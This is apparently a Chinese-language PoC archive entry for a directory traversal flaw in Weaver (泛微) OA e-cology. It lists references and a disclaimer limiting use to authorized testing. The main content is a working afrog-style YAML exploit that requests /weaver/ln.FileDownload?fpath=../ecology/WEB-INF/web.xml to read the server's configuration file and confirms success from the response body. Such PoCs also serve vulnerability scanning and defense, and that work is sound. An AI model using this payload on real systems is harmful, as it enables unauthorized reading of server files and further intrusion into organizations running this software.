---
title: 'e-cology-filedownload-directory-traversal: 泛微OA e-cology 文件下载目录遍历'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-filedownload-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/LLLpkHQqXbgMeXTG5TDDflq975Pw8yL6DAS3q1qj4ivo_84lpoCUUJizWJnm2ZT8Iai3UCmHypLZWEqjVjvwyk7PNMQtpbi8XmfBHM6LOuyEUWDaIqbmtYVzSkpMhz0GX4W841WQ0ZdLkxg
references:
- https://www.cnblogs.com/pursue-security/p/17677229.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-99409
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-FileDownload%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/ecology-filedownload-directory-traversal.yml
- https://www.ddosi.org/afrog/
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEOA-E-Cology-FileDownload%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# e-cology-filedownload-directory-traversal: 泛微OA e-cology 文件下载目录遍历

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LLLpkHQqXbgMeXTG5TDDflq975Pw8yL6DAS3q1qj4ivo_84lpoCUUJizWJnm2ZT8Iai3UCmHypLZWEqjVjvwyk7PNMQtpbi8XmfBHM6LOuyEUWDaIqbmtYVzSkpMhz0GX4W841WQ0ZdLkxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA e-cology 文件下载目录遍历 app="Weaver-OA"

## PoC

```yaml
id: e-cology-filedownload-directory-traversal

info:
  name: 泛微OA e-cology 文件下载目录遍历
  author: l1nk3r
  severity: critical
  description: |-
    泛微OA e-cology 文件下载目录遍历 app="Weaver-OA"
  reference:
    - https://www.weaver.com.cn/cs/securityDownload.asp
  tags: ecology,directory-traversal
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /weaver/ln.FileDownload?fpath=../ecology/WEB-INF/web.xml
    expression: response.status == 200 && response.body.bcontains(b"<url-pattern>/weaver/")
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-filedownload-directory-traversal-泛微oa-e-cology-文件下载目录遍历.yaml`](../../pocs/2025/2025_e-cology-filedownload-directory-traversal-泛微oa-e-cology-文件下载目录遍历.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-filedownload-directory-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17677229.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-99409
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-FileDownload%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/chaitin/xray/blob/f90cf321bc4d294bbf6625a9c4853f3bfdf0a384/pocs/ecology-filedownload-directory-traversal.yml
- https://www.ddosi.org/afrog/
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B3%9B%E5%BE%AEOA-E-Cology-FileDownload%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
